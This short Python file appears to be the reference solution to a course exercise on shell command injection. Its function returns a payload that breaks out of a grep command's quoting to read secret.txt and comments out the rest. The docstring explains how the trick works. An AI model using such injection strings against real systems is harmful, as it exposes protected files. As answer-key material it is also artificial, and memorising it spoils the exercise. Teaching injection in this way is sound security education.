"""3e part 3: reference solution.

The shell runs:  grep -i '' secret.txt #' phonebook.txt
An empty pattern matches every line of secret.txt, and # comments out the rest.
"""


def injection() -> str:
    return "' secret.txt #"


if __name__ == "__main__":
    print(injection())
